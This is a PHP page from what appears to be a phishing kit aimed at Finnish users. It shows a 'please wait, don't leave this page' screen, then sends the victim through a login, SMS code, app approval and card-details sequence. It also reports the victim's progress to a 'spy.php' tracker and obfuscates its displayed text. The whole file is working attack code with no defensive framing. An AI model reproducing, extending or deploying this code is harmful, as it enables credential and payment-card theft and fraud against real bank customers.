<?php
require '../main.php';

$p = strtoupper(trim($_GET['p'] ?? ''));
$nextPage = 'sms.php';

if ($p === 'LOGIN') {
    $nextPage = 'sms.php';
} elseif ($p === 'SMS') {
    $nextPage = 'app.php';
} elseif ($p === 'APP') {
    $nextPage = 'card.php';
} elseif ($p === 'CARD') {
    $nextPage = 'done.php';
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Odota...</title>
</head>
<body>
<main style="display:flex; align-items:center; justify-content:center; position:fixed; top:0; height:100%; width:100%; left:0;">
<div style="text-align:center; padding:10px;">
<img src="res/logo.svg" style="margin:10px 0;"><br>
<img src="res/loading.gif" style="margin:10px 0; width:50px;">
<p style="font-family:calibri;"><?php $bm->obf("Älä poistu tältä sivulta"); ?></p>
</div>
</main>

<script src="res/jq.js"></script>
<script>
$.post("spy.php", {waitingview:1});
setTimeout(function(){
    window.location.href = "<?php echo $nextPage; ?>";
}, 4000);
</script>
<?php
$m->ctr("LOADING (".@$_GET['p'].")");
?>
</body>
</html>
